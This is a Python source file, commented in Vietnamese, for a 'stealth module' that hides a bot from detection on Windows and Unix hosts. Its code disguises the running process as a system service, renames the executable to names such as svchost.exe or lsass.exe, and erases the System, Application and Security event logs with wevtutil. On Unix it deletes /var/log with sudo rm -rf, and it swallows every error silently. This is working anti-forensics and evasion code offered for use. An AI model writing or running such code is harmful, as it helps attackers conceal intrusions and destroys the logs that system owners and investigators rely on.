#!/usr/bin/env python3
"""
Stealth Module
Module ẩn danh và tránh phát hiện cho bot
"""

import os
import sys
import time
import random
import subprocess
from pathlib import Path
from typing import Optional  # ← Thêm dòng này

class StealthModule:
    """Module ẩn danh cho bot"""
    
    def __init__(self):
        self.enabled = False
        self.original_name = None
    
    def enable(self):
        """Kích hoạt stealth mode"""
        self.enabled = True
        self._hide_process()
        self._randomize_name()
        self._clear_logs()
    
    def disable(self):
        """Tắt stealth mode"""
        self.enabled = False
        self._restore_name()
    
    def _hide_process(self):
        """Ẩn process"""
        try:
            if os.name == 'nt':
                import ctypes
                ctypes.windll.kernel32.SetConsoleTitleW("System Service")
            else:
                sys.argv[0] = "[kworker/0:0]"
        except:
            pass
    
    def _randomize_name(self):
        """Random hóa tên file"""
        try:
            current_path = Path(sys.argv[0])
            if current_path.exists():
                self.original_name = current_path.name
                
                names = [
                    'svchost.exe', 'explorer.exe', 'winlogon.exe',
                    'services.exe', 'lsass.exe', 'csrss.exe',
                    'systemd', 'kworker', 'init'
                ]
                new_name = random.choice(names)
                
                if os.name == 'nt':
                    new_path = current_path.parent / new_name
                    if not new_path.exists():
                        current_path.rename(new_path)
                        sys.argv[0] = str(new_path)
        except:
            pass
    
    def _restore_name(self):
        """Khôi phục tên gốc"""
        if self.original_name:
            try:
                current_path = Path(sys.argv[0])
                new_path = current_path.parent / self.original_name
                if not new_path.exists():
                    current_path.rename(new_path)
                    sys.argv[0] = str(new_path)
            except:
                pass
    
    def _clear_logs(self):
        """Xóa dấu vết log"""
        try:
            if os.name == 'nt':
                subprocess.run(['wevtutil', 'cl', 'System'], capture_output=True)
                subprocess.run(['wevtutil', 'cl', 'Application'], capture_output=True)
                subprocess.run(['wevtutil', 'cl', 'Security'], capture_output=True)
            else:
                subprocess.run(['sudo', 'rm', '-rf', '/var/log/*'], capture_output=True)
        except:
            pass
    
    def random_delay(self, min_delay: float = 0.1, max_delay: float = 2.0):
        """Tạo delay ngẫu nhiên để tránh phát hiện"""
        if self.enabled:
            time.sleep(random.uniform(min_delay, max_delay))